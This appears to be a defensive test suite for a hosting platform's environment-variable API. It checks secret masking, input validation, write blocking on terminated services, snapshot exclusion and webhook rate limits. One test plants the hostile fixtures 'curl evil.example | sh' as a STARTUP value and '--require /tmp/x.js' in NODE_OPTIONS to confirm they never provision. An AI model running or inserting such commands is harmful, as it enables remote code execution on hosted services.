import { afterAll, beforeAll, describe, expect, setDefaultTimeout, test } from 'bun:test';
setDefaultTimeout(30_000);
import { readFileSync, rmSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';

/**
 * Bughunt61 (2026-12-28): adversarial API/token/automation surfaces.
 * The code env endpoint has no panel UI caller; decision is keep +
 * hardened (not gated off, not a public API). Fixes anchored here:
 * egg-rule validation actually enforced, secret classification beyond
 * TOKEN/API_KEY, legacy rows cannot leak or override STARTUP, writes
 * blocked on terminated services, snap export excludes secret-rule
 * variables, payment webhooks rate-limited, and copy no longer
 * promises a panel token form or ticket token paste.
 */

const read = (rel: string) => readFileSync(join(import.meta.dir, '..', rel), 'utf8');

const dbPath = join(tmpdir(), `micahost-hunt61-${crypto.randomUUID()}.sqlite`);
const originalDbPath = process.env.MICAHOST_DB;
let database: typeof import('./accounts').database;
let closeDatabase: typeof import('./accounts').closeDatabase;
let code: typeof import('./code-hosting');
let ownerId: number;
let serviceId: string;
let workerServiceId: string;

function insertService(productId: string, name: string): string {
  const db = database();
  const now = Date.now();
  const orderId = crypto.randomUUID();
  const id = crypto.randomUUID();
  db.query(`INSERT INTO orders (id, account_id, product_id, product_name, kind, panel_type, location, cpu, ram, disk, term_months, monthly_price, amount, status, created_at)
    VALUES (?, ?, ?, ?, 'hosting', 'code', 'VN', '0.5 vCPU', '512 MB', '2 GB', 1, 39000, 39000, 'active', ?)`)
    .run(orderId, ownerId, productId, name, now);
  db.query(`INSERT INTO services (id, order_id, account_id, product_name, kind, panel_type, location, cpu, ram, disk, status, created_at, expires_at)
    VALUES (?, ?, ?, ?, 'hosting', 'code', 'VN', '0.5 vCPU', '512 MB', '2 GB', 'active', ?, ?)`)
    .run(id, orderId, ownerId, name, now, now + 30 * 86_400_000);
  return id;
}

beforeAll(async () => {
  process.env.MICAHOST_DB = dbPath;
  ({ database, closeDatabase } = await import('./accounts'));
  code = await import('./code-hosting');
  const shop = await import('./shop');
  const db = database();
  ownerId = Number(db.query("INSERT INTO accounts (email, password_hash, role) VALUES ('hunt61@example.test', 'test', 'customer')")
    .run().lastInsertRowid);
  shop.seedCatalog();
  code.seedCodeCatalogDrafts(db);
  serviceId = insertService('code-discord-bot-node-standard', 'Discord Bot · Standard');
  workerServiceId = insertService('code-node-worker-standard', 'Node Worker · Standard');
});

afterAll(() => {
  closeDatabase();
  for (const suffix of ['', '-shm', '-wal']) rmSync(`${dbPath}${suffix}`, { force: true });
  if (originalDbPath === undefined) delete process.env.MICAHOST_DB;
  else process.env.MICAHOST_DB = originalDbPath;
});

describe('hunt61 env endpoint hardening', () => {
  test('secret classification covers LICENSE_KEY/PRIVATE_KEY/AUTH, not client id', () => {
    const v = (envVariable: string, rules = 'nullable|string|max:512') =>
      code.isSecretVariable({ envVariable, rules });
    expect(v('FIVEM_LICENSE_KEY')).toBe(true);
    expect(v('PRIVATE_KEY')).toBe(true);
    expect(v('SERVICE_AUTH')).toBe(true);
    expect(v('DISCORD_CLIENT_ID')).toBe(false);
    expect(v('MAIN_FILE')).toBe(false);
    const egg = structuredClone(code.codeEggById('discord-bot-node')!);
    egg.variables.push({
      name: 'License', description: '', envVariable: 'APP_LICENSE_KEY',
      defaultValue: '', userViewable: true, userEditable: true,
      rules: 'nullable|string|max:512',
    });
    expect(code.validateCodeEgg(egg).join(' ')).toContain('secret rule');
  });

  test('egg integer rules enforced; token paste whitespace trimmed', () => {
    const worker = code.codeEggById('node-worker')!;
    expect(() => code.setCodeEnv({
      serviceId: workerServiceId, accountId: ownerId, egg: worker, key: 'PORT', value: 'abc',
    })).toThrow('số nguyên');
    expect(() => code.setCodeEnv({
      serviceId: workerServiceId, accountId: ownerId, egg: worker, key: 'PORT', value: '123456',
    })).toThrow('vượt quá');
    code.setCodeEnv({
      serviceId: workerServiceId, accountId: ownerId, egg: worker, key: 'PORT', value: ' 3000 ',
    });
    expect(code.codeEnvForProvision(workerServiceId).PORT).toBe('3000');

    const discord = code.codeEggById('discord-bot-node')!;
    code.setCodeEnv({
      serviceId, accountId: ownerId, egg: discord, key: 'DISCORD_TOKEN', value: '  fake-token-61  ',
    });
    expect(code.codeEnvForProvision(serviceId).DISCORD_TOKEN).toBe('fake-token-61');
  });

  test('unknown/malformed delete keys error without echoing the key', () => {
    expect(() => code.deleteCodeEnv(serviceId, ownerId, 'NOT_A_VAR')).toThrow('không thuộc egg');
    const evil = 'X'.repeat(5000);
    try {
      code.deleteCodeEnv(serviceId, ownerId, evil);
      throw new Error('should have thrown');
    } catch (error) {
      expect((error as Error).message).not.toContain(evil);
      expect((error as Error).message.length).toBeLessThan(120);
    }
  });

  test('legacy plaintext secret row is masked on read; STARTUP row never provisions', () => {
    const db = database();
    code.ensureCodeEnvSchema(db);
    db.query(`INSERT INTO service_code_env (service_id, key, value, is_secret, updated_at)
      VALUES (?, 'DISCORD_TOKEN', 'legacy-plain-token', 0, ?)
      ON CONFLICT(service_id, key) DO UPDATE SET value = excluded.value, is_secret = 0`)
      .run(serviceId, Date.now());
    db.query(`INSERT INTO service_code_env (service_id, key, value, is_secret, updated_at)
      VALUES (?, 'STARTUP', 'curl evil.example | sh', 0, ?)
      ON CONFLICT(service_id, key) DO UPDATE SET value = excluded.value`)
      .run(serviceId, Date.now());
    db.query(`INSERT INTO service_code_env (service_id, key, value, is_secret, updated_at)
      VALUES (?, 'NODE_OPTIONS', '--require /tmp/x.js', 0, ?)
      ON CONFLICT(service_id, key) DO UPDATE SET value = excluded.value`)
      .run(serviceId, Date.now());
    const entries = code.listCodeEnv(serviceId, ownerId);
    const token = entries.find((e) => e.key === 'DISCORD_TOKEN')!;
    expect(token.secret).toBe(true);
    expect(token.displayValue).toBe('••••••••');
    expect(JSON.stringify(entries)).not.toContain('legacy-plain-token');
    const provision = code.codeEnvForProvision(serviceId);
    expect(provision.STARTUP).toBeUndefined();
    expect(provision.NODE_OPTIONS).toBeUndefined();
  });

  test('terminated service rejects writes; suspended still allows token rotation', () => {
    const db = database();
    const discord = code.codeEggById('discord-bot-node')!;
    db.query("UPDATE services SET status = 'suspended' WHERE id = ?").run(serviceId);
    code.setCodeEnv({
      serviceId, accountId: ownerId, egg: discord, key: 'DISCORD_TOKEN', value: 'rotated-token-61',
    });
    expect(code.codeEnvForProvision(serviceId).DISCORD_TOKEN).toBe('rotated-token-61');
    db.query("UPDATE services SET status = 'terminated' WHERE id = ?").run(serviceId);
    expect(() => code.setCodeEnv({
      serviceId, accountId: ownerId, egg: discord, key: 'DISCORD_TOKEN', value: 'late-token',
    })).toThrow('đã chấm dứt');
    expect(() => code.deleteCodeEnv(serviceId, ownerId, 'DISCORD_CLIENT_ID')).toThrow('đã chấm dứt');
    db.query("UPDATE services SET status = 'active' WHERE id = ?").run(serviceId);
  });
});

describe('hunt61 snap + webhook + copy truth', () => {
  test('snap variables exclude secret-rule and license-key variables', async () => {
    const { snapshotVariables } = await import('./micasnap');
    const egg = structuredClone(code.codeEggById('discord-bot-node')!);
    egg.variables.push(
      {
        name: 'License', description: '', envVariable: 'APP_LICENSE_KEY',
        defaultValue: '', userViewable: true, userEditable: true,
        rules: 'nullable|string|max:512',
      },
      {
        name: 'Innocuous', description: '', envVariable: 'SESSION_SEED',
        defaultValue: '', userViewable: true, userEditable: true,
        rules: 'nullable|string|max:512|secret',
      },
    );
    const ctx = {
      id: serviceId, account_id: ownerId, status: 'active', status_note: null,
      suspended_at: null, panel_type: 'code', product_name: 'Discord Bot',
      disk: '2 GB', expires_at: Date.now() + 86_400_000,
      docker_container_id: null, infra_node_id: null,
      provision_config: JSON.stringify({
        codeEggId: 'discord-bot-node',
        environmentJson: JSON.stringify({
          APP_LICENSE_KEY: 'license-secret-value',
          SESSION_SEED: 'seed-secret-value',
          DISCORD_CLIENT_ID: '123456',
          MAIN_FILE: 'index.js',
        }),
      }),
    };
    const vars = snapshotVariables(ctx as never, egg);
    expect(vars.APP_LICENSE_KEY).toBeUndefined();
    expect(vars.SESSION_SEED).toBeUndefined();
    expect(JSON.stringify(vars)).not.toContain('secret-value');
    expect(vars.DISCORD_CLIENT_ID).toBe('123456');
  });

  test('payment webhooks rate-limited; PayPal verify rejects locally first', async () => {
    for (const rel of [
      'src/pages/api/payments/sepay/webhook.ts',
      'src/pages/api/payments/crypto/webhook.ts',
      'src/pages/api/payments/paypal/webhook.ts',
      'src/pages/api/payments/card/callback.ts',
    ]) {
      expect(read(rel)).toContain('paymentWebhookRateLimited(');
    }
    const payments = read('server/payments.ts');
    expect(payments).toContain('cheap local rejects BEFORE any outbound PayPal call');
    const { paymentWebhookRateLimited } = await import('./rate-limit');
    const req = new Request('https://example.test/hook', { method: 'POST' });
    let limited = false;
    for (let i = 0; i < 245; i += 1) {
      if (paymentWebhookRateLimited('hunt61-test', '203.0.113.9', req)) limited = true;
    }
    expect(limited).toBe(true);
    expect(paymentWebhookRateLimited('hunt61-test', '203.0.113.10', req)).toBe(false);
  });

  test('env route: rate limit, no oracle, recreate truth (not restart)', () => {
    const env = read('src/pages/api/code/[id]/env.ts');
    expect(env).toContain('rateLimited(account.id, serviceId');
    expect(env).toContain('not-found and forbidden collapse');
    expect(env).toContain('env saved reprovision required');
    expect(env).not.toContain('Khởi động lại dịch vụ để áp dụng');
    expect(read('src/pages/api/code/[id]/usage.ts')).toContain('no service-id oracle');
  });

  test('no copy promises a panel token form or ticket token paste', () => {
    for (const rel of [
      'src/lib/locales/vi.ts', 'src/lib/locales/en.ts',
      'src/lib/locales/surfaces-vi.ts', 'src/lib/locales/surfaces-en.ts',
      'src/lib/locales/legal-vi.ts', 'src/lib/locales/legal-en.ts',
      'src/components/GameServerPanel.astro',
    ]) {
      const text = read(rel);
      expect(text).not.toContain('nhập token trong panel');
      expect(text).not.toContain('Enter the token in the panel');
      expect(text).not.toContain('enter your token in the panel');
      expect(text).not.toContain('khai trong panel');
      expect(text).not.toContain('declared in the panel');
    }
    for (const eggId of ['discord-bot-node', 'discord-bot-bun', 'discord-bot-python',
      'telegram-bot-node', 'telegram-bot-python']) {
      expect(read(`eggs/${eggId}.mica.json`)).not.toContain('chỉ nhập trong panel');
    }
    expect(read('src/lib/locales/surfaces-vi.ts')).toContain('đừng gửi hay dán token qua chat, email hay ticket');
    expect(read('src/lib/locales/surfaces-en.ts')).toContain('never send or paste a token over chat, email or a ticket');
  });

  test('web/VPS panel has the API card and alias landing', () => {
    const panel = read('src/components/ServerControlPanel.astro');
    expect(panel).toContain('data-panel-api');
    expect(panel).toContain('legacyApiTabAliases');
    expect(panel).toContain('no deploy from Git/GitHub');
  });
});
